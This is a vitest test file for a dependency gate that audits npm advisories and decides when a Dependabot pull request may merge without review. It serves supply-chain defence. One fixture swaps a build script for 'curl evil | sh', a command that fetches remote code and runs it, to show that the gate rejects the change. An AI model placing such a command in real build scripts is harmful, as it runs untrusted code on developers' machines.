import { describe, expect, it } from 'vitest';
import {
  advisories,
  mergeDecision,
  movedPackages,
  newAdvisories,
  type MergeInput,
} from '../../scripts/dependency-gate';

const report = (vulns: Record<string, (string | { url: string })[]>) => ({
  vulnerabilities: Object.fromEntries(Object.entries(vulns).map(([k, via]) => [k, { via }])),
});

describe('the audit compares a pull request with its base', () => {
  it('counts an advisory once, at the package that carries it', () => {
    const r = report({ tar: [{ url: 'GHSA-1' }], '@mapbox/node-pre-gyp': ['tar'] });
    expect([...advisories(r)]).toEqual(['tar GHSA-1']);
  });

  it('passes a bump that fixes some advisories and leaves others standing', () => {
    const base = report({ tar: [{ url: 'GHSA-1' }], zod: [{ url: 'GHSA-2' }] });
    const head = report({ tar: [{ url: 'GHSA-1' }] });
    expect(newAdvisories(base, head)).toEqual([]);
  });

  it('fails a bump that brings in an advisory', () => {
    const base = report({ tar: [{ url: 'GHSA-1' }] });
    const head = report({ tar: [{ url: 'GHSA-1' }], glob: [{ url: 'GHSA-3' }] });
    expect(newAdvisories(base, head)).toEqual(['glob GHSA-3']);
  });

  it('refuses to read a failed audit as a clean one', () => {
    expect(() => newAdvisories(report({}), { error: { code: 'ENOTFOUND' } } as never)).toThrow(/not an audit report/);
  });
});

const lock = (versions: Record<string, string>) => ({
  packages: {
    '': {},
    ...Object.fromEntries(Object.entries(versions).map(([k, version]) => [`node_modules/${k}`, { version }])),
  },
});
const manifest = (deps: Record<string, string>) => ({
  name: 'site',
  scripts: { build: 'astro build' },
  dependencies: deps,
});

/** A clean minor bump of `astro`, to vary one thing at a time from. */
const bump = (over: Partial<{ files: string[]; headLock: Record<string, string>; headManifest: object }> = {}) =>
  ({
    files: over.files ?? ['package.json', 'package-lock.json'],
    base: { manifest: manifest({ astro: '^7.4.5' }), lock: lock({ astro: '7.4.5', sharp: '0.35.4' }) },
    head: {
      manifest: (over.headManifest ?? manifest({ astro: '^7.4.14' })) as MergeInput['head']['manifest'],
      lock: lock(over.headLock ?? { astro: '7.4.14', sharp: '0.35.4' }),
    },
  }) satisfies MergeInput;

describe('a Dependabot pull request merges unattended only when', () => {
  it('it is versions and nothing else', () => {
    expect(mergeDecision(bump())).toEqual([]);
  });

  it('— not when it touches any other file', () => {
    expect(mergeDecision(bump({ files: ['package-lock.json', '.github/workflows/verify.yml'] }))).toEqual([
      expect.stringContaining('verify.yml'),
    ]);
  });

  it('— not when package.json changes more than a version', () => {
    const sneaky = { ...manifest({ astro: '^7.4.14' }), scripts: { build: 'curl evil | sh' } };
    expect(mergeDecision(bump({ headManifest: sneaky }))).toEqual([expect.stringContaining('more than dependency')]);
  });

  it('— not when it moves the editor, even transitively', () => {
    const reasons = mergeDecision(
      bump({ headLock: { astro: '7.4.14', sharp: '0.35.4', 'prosemirror-model': '1.26.0' } }),
    );
    expect(reasons).toEqual([expect.stringContaining('prosemirror-model')]);
  });

  it('— not when it moves daisyUI or a TipTap package', () => {
    const reasons = mergeDecision(
      bump({ headLock: { astro: '7.4.14', sharp: '0.35.4', daisyui: '5.8.3', '@tiptap/core': '3.35.1' } }),
    );
    expect(reasons[0]).toMatch(/@tiptap\/core, daisyui/);
  });

  it('— not when a direct dependency crosses a major', () => {
    expect(mergeDecision(bump({ headLock: { astro: '8.0.0', sharp: '0.35.4' } }))).toEqual([
      expect.stringContaining('major version: astro'),
    ]);
  });
});

describe('movedPackages', () => {
  it('names nested copies by package, and sees additions and removals', () => {
    const base = {
      packages: {
        '': {},
        'node_modules/a/node_modules/@s/b': { version: '1.0.0' },
        'node_modules/c': { version: '1.0.0' },
      },
    };
    const head = {
      packages: {
        '': {},
        'node_modules/a/node_modules/@s/b': { version: '1.0.1' },
        'node_modules/d': { version: '1.0.0' },
      },
    };
    expect(movedPackages(base, head)).toEqual(['@s/b', 'c', 'd']);
  });
});
